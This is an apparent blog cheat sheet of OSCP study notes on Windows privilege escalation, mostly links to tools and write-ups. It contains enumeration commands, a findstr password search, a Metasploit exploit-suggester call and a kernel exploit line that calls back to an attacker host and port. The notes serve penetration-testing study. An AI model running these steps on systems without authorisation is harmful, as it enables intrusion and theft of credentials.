---
layout: post
title: Windows Privilege Escalation
---

There is a ton of [great resources](#extra-resources) of privilege escalation techniques on Windows. However, I still want to create my own cheat sheet of this difficult topic along my OSCP journey as I didn't know anything about Windows Internal :(. I recently bought 2 Udemy courses focusing on Windows PrivEsc: [Windows Privilege Escalation for OSCP & Beyond!](https://www.udemy.com/course/windows-privilege-escalation/) and [Windows Privilege Escalation for Beginners](https://www.udemy.com/course/windows-privilege-escalation-for-beginners/). Both courses are awesome for OSCP students like me. Here I take notes and add more useful stuff I've collected based on their outlines and existing cheat sheets on that topic as well.
## A - Initial Enumeration

### 1. System Enumeration

#### System information

~~~
> systeminfo
# Only ouputs important information
> systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
> hostname
~~~

#### wmic: Windows Management Instrumentation Command-line

~~~
> wmic /?
# Quick Fix Engineering
> wmic qfe 
> wmic qfe get Caption,Description,HotFixID,InstalledOn
> wmic logicaldisk get Caption,Description,ProviderName
~~~

### 2. User Enumeration

~~~
> whoami
> whoami /priv
> whoami /groups
~~~

~~~
> net user
> net user administrator

> net localgroup
> net localgroup administrators
~~~

### 3. Network Enumeration

~~~
> ipconfig /all
> arp -a
> route print
> netstat -ano 
~~~

### 4. Password Hunting

~~~
> findstr /si password *.txt *.ini *.config
~~~

### 5. A/V and Firewall Enumeration

~~~
# Service Control
> sc query windefend
> sc queryex type= service
~~~

~~~
> netsh advfirewall firewall dump
> netsh firewall show state
> netsh firewall show config
~~~

## B - Automated Tools

- [winPEAS](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)
- [Windows Priv Esc Checklist](https://book.hacktricks.xyz/windows/checklist-windows-privilege-escalation)
- [Sherlock](https://github.com/rasta-mouse/Sherlock)
- [Watson](https://github.com/rasta-mouse/Watson)
- [PowerUp](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)
- [JAWS](https://github.com/411Hall/JAWS)
- [Windows Exploit Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [Metasploit Local Exploit Suggester](https://blog.rapid7.com/2015/08/11/metasploit-local-exploit-suggester-do-less-get-more/)
- [Seatbelt](https://github.com/GhostPack/Seatbelt)
- [SharpUp](https://github.com/GhostPack/SharpUp)

~~~
meterpreter> run post/multi/recon/local_exploit_suggester
~~~

## C - Escalation Paths

### 1. Kernel Exploits

- <https://github.com/SecWiki/windows-kernel-exploits>

### Writeups

- [MS10-059](https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS10-059): [HTB - Devel](https://0xdf.gitlab.io/2019/03/05/htb-devel.html)

  ~~~
  > ms.exe $LHOST $LPORT
  ~~~

- MS15-051: [HTB-Bastard](https://0xdf.gitlab.io/2019/03/12/htb-bastard.html)
- [COMahawk](https://github.com/apt69/COMahawk)

### 2. Passwords and Port Forwarding

### 3. Windows Subsystem for Linux

### 4. Impersonation and Potato Attacks

#### Hot Potato

- <https://foxglovesecurity.com/2016/01/16/hot-potato/>

#### MS16-075 Rotten Potato

#### Juicy Potato

- <https://ohpe.it/juicy-potato/>
- <https://ohpe.it/juicy-potato/CLSID/>

#### Rogue Potato

- https://github.com/antonioCoco/RoguePotato

### Writeups

- [HTB-Jeeves](https://forum.hackthebox.eu/discussion/761/jeeves-writeup-by-onlyamedic): RottenPotato

### 5. getsystem

### 6. RunAs

### 7. Registry

### 8. Executable Files

### 9. Startup Applications

### 10. DLL Hijacking

<https://pentestlab.blog/2017/03/27/dll-hijacking/>

### 11. Service Permissions (Paths)

#### Binary Paths

#### Unquoted Service Paths

- [part 1](https://www.youtube.com/watch?v=G9yn3qNq7Vw), [part 2](https://www.youtube.com/watch?v=jfZ8FKTFNTE), [part 3](https://www.youtube.com/watch?v=RORaqh1DIco)

### 12. CVE-2019-1388

## Extra Resources ##

- <https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html>

- <https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/>

- [https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology and Resources/Windows - Privilege Escalation.md)

- <https://www.fuzzysecurity.com/tutorials/16.html>

- <https://tryhackme.com/room/windowsprivescarena>

- <https://guif.re/windowseop>

- <https://github.com/phackt/pentest/tree/master/privesc>

- <https://lolbas-project.github.io/#>

- <https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/>

- <https://github.com/frizb/Windows-Privilege-Escalation>

- <https://www.roguesecurity.in/2018/12/02/a-guide-for-windows-penetration-testing/>

- LPE Workshop ([docs](https://github.com/sagishahar/lpeworkshop), [walkthrough](https://github.com/J3rryBl4nks/LPEWalkthrough))

- <https://vulndev.io/notes/2019/01/01/windows.html#general

- https://medium.com/@arnavtripathy98/windows-privilege-escalation-basics-1b52c24216ed

- https://github.com/frizb/Windows-Privilege-Escalation

- https://github.com/dostoevskylabs/dostoevsky-pentest-notes/blob/master/chapter-4.md

- https://github.com/vitalysim/Awesome-Hacking-Resources#privilege-escalation

  <!-- #### 2. Insecure Service Permissions

- Download: <https://xor.cat/2017/09/05/sysinternals-accesschk-accepteula/>

~~~
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
~~~

### Bypassing UAC

<https://enigma0x3.net/2016/07/22/bypassing-uac-on-windows-10-using-disk-cleanup/>
<https://github.com/hfiref0x/UACME>

#### 3. Abusing Token Privileges

<https://github.com/hatRiot/token-priv> -->





## Bonus: Linux Privilege Escalation

- First try `history`,`cat .bash_history` or some stupid passwords for a quick win

### Resources

- https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/
- https://insidetrust.blogspot.com/2011/04/quick-guide-to-linux-privilege.html
- <https://payatu.com/guide-linux-privilege-escalation>
- https://github.com/dostoevskylabs/dostoevsky-pentest-notes/blob/master/chapter-5.md
- [https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology and Resources/Linux - Privilege Escalation.md)
- https://medium.com/@sushantkamble/windows-privilege-escalation-without-metasploit-9bad5fbb5666
- https://github.com/frizb/Linux-Privilege-Escalation/blob/master/README.md
- [Linux Kernel Exploits](https://github.com/lucyoa/kernel-exploits)
- https://percussiveelbow.github.io/linux-privesc/
- https://blog.mzfr.me/linux-priv-esc

- Wildcards: https://www.helpnetsecurity.com/2014/06/27/exploiting-wildcards-on-linux/, https://www.exploit-db.com/papers/33930

